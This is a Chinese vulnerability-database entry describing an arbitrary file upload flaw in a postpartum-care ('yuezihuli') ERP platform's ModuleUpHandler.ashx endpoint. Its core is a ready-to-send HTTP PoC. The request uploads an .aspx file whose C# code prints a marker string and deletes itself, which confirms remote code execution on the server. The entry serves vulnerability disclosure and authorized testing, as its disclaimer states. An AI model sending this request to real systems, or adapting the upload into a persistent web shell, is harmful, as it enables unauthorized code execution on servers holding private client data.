---
title: 月子护理ERP管理平台 /Page/upload/ModuleUpHandler.ashx 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: yuezihuli ERP
published: '2024-04-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/f755f908-4081-4311-ba22-8ad696169a54
biupoc_url: https://poc.biu.life/ti/bLklOky9CgxqWF7B_6N3fr2lofnZzGaz93tOhy3Imle_gpc3uxhy7Wv3LoLo_Z0XkWs23lgOXmLy_ObK6V-Utx_LILbIgpgCw_nduirM--XgBs3iSVOFEUk4q00licQGRF6S6y_AcypQXxXOagXqAzY
references:
- https://mrxn.net/jswz/mamabaohe-ModuleUpHandler-rce.html
- https://deded.de/archives/d8871e8d-9fb2-4cba-8ce5-b612358e901b
- https://mrxn.net/jswz/mamabaohe-AttachedHandler-rce.html
- https://mrxn.net/jswz/mamabaohe-UploadComponentHandler-rce.html
- https://github.com/Mr-xn/Penetration_Testing_POC
---

# 月子护理ERP管理平台 /Page/upload/ModuleUpHandler.ashx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bLklOky9CgxqWF7B_6N3fr2lofnZzGaz93tOhy3Imle_gpc3uxhy7Wv3LoLo_Z0XkWs23lgOXmLy_ObK6V-Utx_LILbIgpgCw_nduirM--XgBs3iSVOFEUk4q00licQGRF6S6y_AcypQXxXOagXqAzY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：yuezihuli ERP
- **收录日期**：2024-04-16
- **PoC 状态**：Public

## 描述

月子会所ERP管理云平台ModuleUpHandler任意文件上传漏洞。

## PoC

```http
POST /Page/upload/ModuleUpHandler.ashx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 369
Content-Type: multipart/form-data; boundary=00content0boundary00
Cookie: 
Accept-Encoding: gzip

--00content0boundary00
Content-Disposition: form-data; name="file"; filename="uwimfllx.aspx"

<%@ Page Language="C#" %><script runat="server">protected void Page_Load(object sender, EventArgs e){Response.Write("136928f8338842b6e34cd5805ffbc7b5");Response.Flush();System.IO.File.Delete(Server.MapPath(Request.Url.AbsolutePath)); }</script>
--00content0boundary00--
```

独立文件：[`pocs/2024/2024_月子护理erp管理平台-page-upload-moduleuphandler-ashx-任意文件上传漏洞.http`](../../pocs/2024/2024_月子护理erp管理平台-page-upload-moduleuphandler-ashx-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/f755f908-4081-4311-ba22-8ad696169a54
- https://mrxn.net/jswz/mamabaohe-ModuleUpHandler-rce.html
- https://deded.de/archives/d8871e8d-9fb2-4cba-8ce5-b612358e901b
- https://mrxn.net/jswz/mamabaohe-AttachedHandler-rce.html
- https://mrxn.net/jswz/mamabaohe-UploadComponentHandler-rce.html
- https://github.com/Mr-xn/Penetration_Testing_POC
